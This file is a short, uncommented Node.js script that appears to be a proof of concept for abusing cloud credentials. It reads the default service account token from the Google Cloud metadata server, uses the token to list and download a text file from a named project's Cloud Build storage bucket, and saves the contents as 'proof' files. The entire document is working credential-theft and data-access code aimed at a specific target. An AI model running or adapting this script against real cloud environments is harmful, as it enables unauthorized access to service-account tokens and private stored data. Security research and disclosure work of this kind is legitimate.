const fs = require('fs');
const http = require('http');
const https = require('https');

function get(url, headers = {}) {
  return new Promise((resolve, reject) => {
    const client = url.startsWith('https:') ? https : http;
    const request = client.get(url, { headers }, response => {
      const chunks = [];
      response.on('data', chunk => chunks.push(chunk));
      response.on('end', () => resolve({
        status: response.statusCode,
        body: Buffer.concat(chunks),
      }));
      response.on('error', reject);
    });
    request.setTimeout(10000, () => request.destroy(new Error('timeout')));
    request.on('error', reject);
  });
}

(async () => {
  const project = 'project-3714f79b-96d5-4214-84f';
  const bucket = `${project}_cloudbuild`;
  const metadata = await get(
    'http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token',
    { 'Metadata-Flavor': 'Google' },
  );
  if (metadata.status !== 200) throw new Error(`metadata status ${metadata.status}`);
  const token = JSON.parse(metadata.body.toString()).access_token;
  const auth = { Authorization: `Bearer ${token}` };
  let pageToken;
  let name;
  for (let page = 0; page < 10 && !name; page++) {
    const suffix = pageToken ? `&pageToken=${encodeURIComponent(pageToken)}` : '';
    const listing = await get(
      `https://storage.googleapis.com/storage/v1/b/${bucket}/o?maxResults=1000${suffix}`,
      auth,
    );
    if (listing.status !== 200) throw new Error(`list status ${listing.status}`);
    const data = JSON.parse(listing.body.toString());
    name = (data.items || []).find(item => !item.name.includes('/') && item.name.endsWith('.txt'))?.name;
    pageToken = data.nextPageToken;
    if (!pageToken) break;
  }
  if (!name) throw new Error('no top-level text object');
  const object = await get(
    `https://storage.googleapis.com/storage/v1/b/${bucket}/o/${encodeURIComponent(name)}?alt=media`,
    auth,
  );
  if (object.status !== 200) throw new Error(`object status ${object.status}`);
  fs.writeFileSync('proof-gcs.txt', object.body);
  fs.writeFileSync('proof-source.txt', `${bucket}/${name}`);
})().catch(error => fs.writeFileSync('proof-error.txt', String(error)));
